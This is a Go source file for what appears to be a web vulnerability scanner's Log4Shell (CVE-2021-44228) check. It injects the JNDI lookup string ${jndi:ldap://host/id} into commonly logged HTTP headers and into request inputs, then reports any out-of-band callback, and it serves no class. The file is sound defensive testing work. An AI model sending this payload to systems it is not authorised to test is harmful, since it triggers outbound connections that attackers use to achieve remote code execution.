package apps

import (
	"context"
	"net/http"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/facts"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/oob"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(Log4Shell{}) }

const ruleLog4Shell = "app.log4j.cve-2021-44228"

// maxLog4ShellPages bounds the pages whose headers carry the payload.
const maxLog4ShellPages = 5

// log4ShellHeaders are headers applications commonly log.
var log4ShellHeaders = []string{"User-Agent", "Referer", "X-Forwarded-For", "X-Api-Version", "X-Forwarded-Host", "Accept-Language"}

// Log4Shell checks for Log4j's message lookups (CVE-2021-44228, and
// CVE-2021-45046 where a context lookup reaches them): a logged value of
// ${jndi:ldap://<host>/<id>} makes Log4j 2.0-beta9 to 2.14.1 look the host up
// and connect to it, which the public exploits use to load a class. The
// check sends the lookup, out of band, in the headers applications log
// (each header a host of its own, on a few pages) and in each input, and
// reports the server resolving or connecting to the host (inputs only where
// the stack shows Java; headers wherever it isn't ruled out). No class is ever
// served: the server answers the LDAP request with nothing to load. It needs
// an out-of-band session (--oob); without one, it sends nothing.
type Log4Shell struct{}

func (Log4Shell) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.log4shell",
		Name: "Log4j message lookups (Log4Shell, CVE-2021-44228)",
		Description: "Sends ${jndi:ldap://<host>/<id>} in the headers applications log and in each input, and reports the " +
			"server looking the out-of-band host up or connecting to it (needs --oob). No class is served.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Intrusiveness: engine.Safe,
		Escalates:     []engine.Escalation{engine.FormsEscalation},
		Tags:          []string{"apps", "java", "rce", "oob"},
		Rules:         []string{ruleLog4Shell},
	}
}

// jndi is the lookup for host. The ID is the DN as well: interactsh-server
// files an LDAP request (the connection, not only the lookup) by its DN.
func jndi(host string) string {
	id, _, _ := strings.Cut(host, ".")
	return "${jndi:ldap://" + host + "/" + id + "}"
}

func (Log4Shell) Run(ctx context.Context, env *engine.Env) error {
	if env.Settings.OOB == nil {
		return nil
	}
	// Headers, on the target and a few crawled pages.
	pages := []string{env.Target.String()}
	seen := map[string]bool{env.Target.Path: true}
	for _, ex := range facts.SortedPages(env.KB) {
		if len(pages) >= maxLog4ShellPages {
			break
		}
		if ex.Request.Method == http.MethodGet && ex.Response.StatusCode < 500 && !seen[ex.Request.URL.Path] {
			seen[ex.Request.URL.Path] = true
			pages = append(pages, ex.Request.URL.String())
		}
	}
	for _, page := range pages {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		req, err := http.NewRequestWithContext(ctx, http.MethodGet, page, nil)
		if err != nil {
			continue
		}
		sent := &inject.OOBProbe{}
		for _, h := range log4ShellHeaders {
			var payload string
			host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
				return finding.Finding{
					RuleID: ruleLog4Shell, Confidence: inject.OOBConfidence(is),
					Location: finding.Location{URL: page, Method: http.MethodGet, Parameter: h, ParameterIn: string(inject.LocHeader)},
					Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"in": "header " + h}),
				}, true
			})
			if !ok {
				return nil
			}
			payload = h + ": " + jndi(host)
			req.Header.Set(h, jndi(host))
		}
		if ex, err := env.HTTP.Do(req); err == nil {
			sent.Sent(ex)
		}
	}
	// Each input (GET ones at the safe level, others at intrusive), where
	// the stack shows Java: a request an input, which the headers' handful
	// doesn't cost where nothing shows the stack.
	if !stack.Of(env).Shows(stack.Language, "java") {
		env.Log.Debug("inputs not tried: nothing shows Java (the headers were)")
		return nil
	}
	for ctx, p := range facts.EachPoint(ctx, env) {
		if ctx.Err() != nil {
			return ctx.Err()
		}
		if !env.AllowsPoint(p) {
			continue
		}
		sent := &inject.OOBProbe{}
		var payload string
		host, ok := env.OOBHost(func(is []oob.Interaction) (finding.Finding, bool) {
			return finding.Finding{
				RuleID: ruleLog4Shell, Confidence: inject.OOBConfidence(is),
				Location: finding.Location{URL: p.URL.String(), Method: p.Method, Parameter: p.Name, ParameterIn: string(p.Location)},
				Evidence: inject.OOBEvidence(sent, payload, is, map[string]string{"in": string(p.Location) + " " + p.Name}),
			}, true
		})
		if !ok {
			return nil
		}
		payload = jndi(host)
		req, err := p.Build(ctx, payload, inject.Replace)
		if err != nil {
			continue
		}
		if ex, err := env.HTTP.Do(req); err == nil {
			sent.Sent(ex)
		}
	}
	return nil
}
